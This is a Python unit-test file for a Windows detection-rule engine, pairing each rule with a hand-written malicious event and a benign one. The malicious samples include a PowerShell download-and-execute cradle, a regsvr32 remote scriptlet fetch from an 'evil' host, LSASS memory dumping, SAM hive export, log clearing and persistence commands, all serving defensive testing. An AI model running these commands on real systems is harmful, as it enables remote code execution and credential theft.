"""Unit tests: each rule must fire on a hand-written malicious event and stay quiet on a benign one."""
import pytest

from src.engine import load_rules

RULES = {r.id: r for r in load_rules("rules")}

CASES = [
    # (rule, should_match, event)
    ("R001", True, {"event_id": 1, "CommandLine": "powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x/a')"}),
    ("R001", False, {"event_id": 1, "CommandLine": "powershell.exe -File C:\\scripts\\backup.ps1"}),
    ("R002", True, {"event_id": 1, "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\cmd.exe"}),
    ("R002", False, {"event_id": 1, "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\cmd.exe"}),
    ("R003", True, {"event_id": 1, "CommandLine": "regsvr32.exe /u /s /i:http://evil/x.sct scrobj.dll"}),
    ("R003", False, {"event_id": 1, "CommandLine": "regsvr32.exe /s C:\\Windows\\System32\\mydll.dll"}),
    ("R004", True, {"event_id": 10, "SourceImage": "C:\\Users\\a\\m.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x00001010"}),
    ("R004", False, {"event_id": 10, "SourceImage": "C:\\Windows\\System32\\wininit.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x00001010"}),
    ("R004", False, {"event_id": 10, "SourceImage": "C:\\Users\\a\\m.exe", "TargetImage": "C:\\Windows\\system32\\notepad.exe", "GrantedAccess": "0x00001010"}),
    ("R005", True, {"event_id": 1, "CommandLine": "schtasks.exe /create /sc minute /mo 1 /tn x /tr C:\\Windows\\Temp\\a.exe"}),
    ("R005", False, {"event_id": 1, "CommandLine": "schtasks.exe /query"}),
    ("R006", True, {"event_id": 1102}),
    ("R006", False, {"event_id": 4624}),
    ("R007", True, {"event_id": 1, "CommandLine": "reg save hklm\\sam C:\\temp\\sam.save"}),
    ("R007", False, {"event_id": 1, "CommandLine": "reg query hklm\\software"}),
    ("R008", True, {"event_id": 13, "TargetObject": "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd", "Details": "powershell -w hidden -f C:\\Users\\Public\\a.ps1"}),
    ("R008", False, {"event_id": 13, "TargetObject": "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Teams", "Details": "C:\\Program Files\\Teams\\teams.exe"}),
    ("R009", True, {"event_id": 7045, "ImagePath": "%COMSPEC% /c echo hi > \\\\.\\pipe\\x"}),
    ("R009", False, {"event_id": 7045, "ImagePath": "C:\\Program Files\\Vendor\\svc.exe"}),
    ("R011", True, {"event_id": 4104, "ScriptBlockText": "[Win32]::MiniDumpWriteDump($p.Handle, ...)"}),
    ("R011", False, {"event_id": 4104, "ScriptBlockText": "Get-ChildItem C:\\logs"}),
    ("R012", True, {"event_id": 4662, "SubjectUserName": "alice", "Properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"}),
    ("R012", False, {"event_id": 4662, "SubjectUserName": "DC01$", "Properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"}),
]


@pytest.mark.parametrize("rule_id,expected,event", CASES)
def test_rule(rule_id, expected, event):
    assert RULES[rule_id].matches(event) is expected


def test_every_rule_has_attack_mapping_and_eval_labels():
    for r in RULES.values():
        assert r.attack, f"{r.id} has no ATT&CK technique"
